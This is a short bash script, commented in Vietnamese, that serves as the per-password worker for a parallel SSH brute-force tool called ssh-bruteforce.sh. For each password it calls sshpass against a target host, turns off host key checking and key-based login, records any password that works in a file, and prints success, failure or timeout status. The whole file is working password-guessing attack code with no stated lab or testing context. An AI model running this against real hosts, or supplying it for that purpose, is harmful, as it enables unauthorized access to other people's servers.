#!/usr/bin/env bash
# Thử 1 mật khẩu qua SSH (được ssh-bruteforce.sh gọi song song). Tham số: <số thứ tự> <mật khẩu>
n=$1; pw=$2
[ -e "$FOUND" ] && exit 0
sshpass -p "$pw" ssh -n -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR \
    -o PubkeyAuthentication=no -o PreferredAuthentications=password -o NumberOfPasswordPrompts=1 \
    -o ConnectTimeout=4 -o ServerAliveInterval=2 -o ServerAliveCountMax=2 "${LOGIN}@${TARGET}" true 2>/tmp/bf-err.$$
rc=$?
err=$(cat /tmp/bf-err.$$); rm -f /tmp/bf-err.$$
if [ "${EN:-0}" = 1 ]; then M_OK="LOGIN SUCCESS"; M_BAD="wrong"; M_TO="no connection (timeout, blocked?)"
else M_OK="ĐĂNG NHẬP THÀNH CÔNG"; M_BAD="sai"; M_TO="không kết nối được (timeout, bị chặn?)"; fi
if [ $rc -eq 0 ]; then
  echo "$pw" > "$FOUND"; echo "[+] $(date +%T) #$n '$pw' -> $M_OK"
elif [ $rc -eq 5 ] || echo "$err" | grep -q 'Permission denied'; then
  echo "[-] $(date +%T) #$n '$pw' -> $M_BAD"
else
  echo "[x] $(date +%T) #$n '$pw' -> $M_TO"
fi
exit 0
